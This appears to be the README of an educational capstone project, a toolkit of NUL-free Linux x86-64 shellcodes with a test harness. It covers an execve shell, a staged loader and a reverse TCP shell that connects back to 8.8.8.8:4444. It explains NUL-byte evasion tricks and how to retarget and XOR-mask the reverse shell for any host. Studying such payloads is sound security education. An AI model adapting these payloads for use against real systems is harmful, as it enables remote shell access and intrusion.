# Capstone 04 — shellcode-toolkit

A collection of small, NUL-byte-free Linux x86-64 shellcodes, plus a
harness (`sc_test`) that loads any of them into an RWX page and jumps
in. All shellcodes are assembled with `nasm -f bin` to raw byte
streams that can be embedded into another program's input.

## Shellcodes

| file              | bytes | what it does                                |
| ----------------- | ----: | ------------------------------------------- |
| `exit42.bin`      | 8     | `sys_exit(42)` — for testing the harness    |
| `execve.bin`      | 25    | `execve("/bin/sh", NULL, NULL)`             |
| `reverse_tcp.bin` | 77    | connect-back to `8.8.8.8:4444`, dup2 fds, execve sh |
| `staged.bin`      | 19    | read up to 1024 bytes from stdin, jump in   |

All four are **NUL-byte free** — verified by the test suite. That's the
key property that lets shellcode survive being copied through
`strcpy`/`strcat` or any C-string boundary.

## What's interesting

- **The "//bin/sh" trick** in `execve.asm`: the canonical "/bin/sh\0"
  C-string has a literal NUL terminator, which we can't have in the
  shellcode bytes. So we use `//bin/sh` (8 bytes, no NUL anywhere)
  and push 0 separately for the C-string terminator. The double slash
  is collapsed to one by `execve`.
- **The sockaddr_in NUL dodge** in `reverse_tcp.asm`: the obvious
  encoding `0x080808085C110002` has a `00` byte (between the htons'd
  port and the `AF_INET=2` family field). We instead load
  `0x080808085C112002` (family wrong by 0x2000), push it, then patch
  the family byte to 0 with a single `sub byte [rsp+1], 0x20`. The
  obvious workaround `sub ax, 0x2000` itself has `00 20` in the
  imm16, so it doesn't work — you have to alter byte-sized data.
- **Stage 1 / Stage 2** in `staged.asm`: the harness passes the RWX
  page address in `rdi`. Stage 1 reads up to 1024 bytes from stdin
  into `page+0x40` and jumps there. Test feeds `exit42.bin` as
  stage 2:
  ```
  ./sc_test staged.bin < exit42.bin    # rc = 42
  ```

## Files

| file              | purpose                                       |
| ----------------- | --------------------------------------------- |
| `sc_test.c`       | harness: loads a shellcode and calls it      |
| `exit42.asm`      | smallest useful shellcode                     |
| `execve.asm`      | spawn a shell                                 |
| `reverse_tcp.asm` | connect-back over TCP (not executed in tests) |
| `staged.asm`      | first stage that loads more bytes from stdin  |

## Build & test

```bash
make
./test.sh

# play with them:
./sc_test exit42.bin               # exits 42
echo "echo PWN" | ./sc_test execve.bin
./sc_test staged.bin < execve.bin  # use execve as stage 2

# NOT recommended:
./sc_test reverse_tcp.bin          # would actually try to connect
```

## Adapting reverse_tcp

To target a different host or port, you need to recompute the qword
that ends up on the stack as the sockaddr_in's low 8 bytes. With:

```
family = 2
port_be = htons(YOUR_PORT)             # bytes in memory
ip_be   = htonl(inet_aton(YOUR_IP))    # bytes in memory
qword   = (ip_be << 32) | (port_be << 16) | family
```

If any byte of `qword` is `0x00`, perturb that byte (e.g., add `0x20`
to it) and add a corresponding `sub byte [rsp+N], 0x20` after the
push to fix it back. For more exotic targets, XOR all 8 bytes with a
key constant — and emit a runtime `XOR qword [rsp], key` after the
push to un-mask.
